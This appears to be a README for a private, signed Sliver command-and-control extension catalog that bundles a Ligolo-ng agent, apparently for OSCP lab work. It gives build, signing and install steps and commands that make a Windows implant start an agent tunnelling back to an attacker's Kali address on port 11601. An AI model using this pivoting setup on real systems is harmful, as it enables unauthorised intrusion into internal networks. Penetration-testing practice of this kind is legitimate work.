# Private Ligolo Armory

This is a private, signed Sliver Armory catalog for the Windows x64 Ligolo agent. It uses Sliver's normal `armory add` and `armory install` commands. The package and index are signed with Minisign. The signing key stays outside this workspace at `~/.config/oscp-ligolo-armory/minisign.key`.

## Install from the private GitHub release

The release contains a signed Armory index and extension package. On Kali, install the small authentication helper once; it reads the token from your existing GitHub CLI login without putting a token in the command line:

```sh
install -m 700 auth_github.sh ~/.local/bin/oscp-armory-auth
```

In the Sliver console:

```text
armory add oscp-ligolo --url https://api.github.com/repos/dimasma0305/oscp-ligolo-armory/releases --pubkey RWT2KOLEdDvTpXUQ4R3mAFL3G0tReNsKaSe+9hHenutxqtl+0aGZNbrc --authcmd /home/kali/.local/bin/oscp-armory-auth
armory install ligolo-start --armory oscp-ligolo
```

Sliver saves its Armory configuration locally, including the current authorization header. Keep `~/.sliver-client/armories.json` private. The signing key is never published.

## Build and serve locally

From this directory:

```sh
python3 build_armory.py --agent /path/to/windows/agent.exe
python3 -m http.server 18376 --bind 127.0.0.1 --directory dist
```

The build prints the public key. Keep the HTTP server running while installing or updating. The build embeds the supplied agent in `ligolo.dll` and writes the signed package and index to `dist/`. In the OSCP workspace, `--agent` may be omitted because it defaults to `tools/ligolo-ng-0.9.2/agent.exe`.

For a GitHub release, build with `--github-repo OWNER/REPO`, then upload `dist/armory.json`, `dist/armory.minisig`, `dist/ligolo-start.tar.gz`, and `dist/ligolo-start.minisig` as release assets. This puts the GitHub release URL in the signed index. The private signing key stays in `~/.config/oscp-ligolo-armory/minisign.key`.

## Install from the local catalog

```text
armory add oscp-ligolo --url http://127.0.0.1:18376/index.json --pubkey <PUBLIC_KEY>
armory install ligolo-start --armory oscp-ligolo
extensions
```

The catalog contains one package that provides `ligolo-start`, `ligolo-status`, and `ligolo-stop`. After selecting a Windows x64 session:

```text
use <SESSION_ID>
ligolo-start <KALI_VPN_IP>:11601
ligolo-status
ligolo-stop
```

The selected implant starts a separate Windows Ligolo agent process. Run the Ligolo proxy and manage tunnels from Kali. Rebuild and use `armory install ligolo-start --armory oscp-ligolo --force` to update the extension.
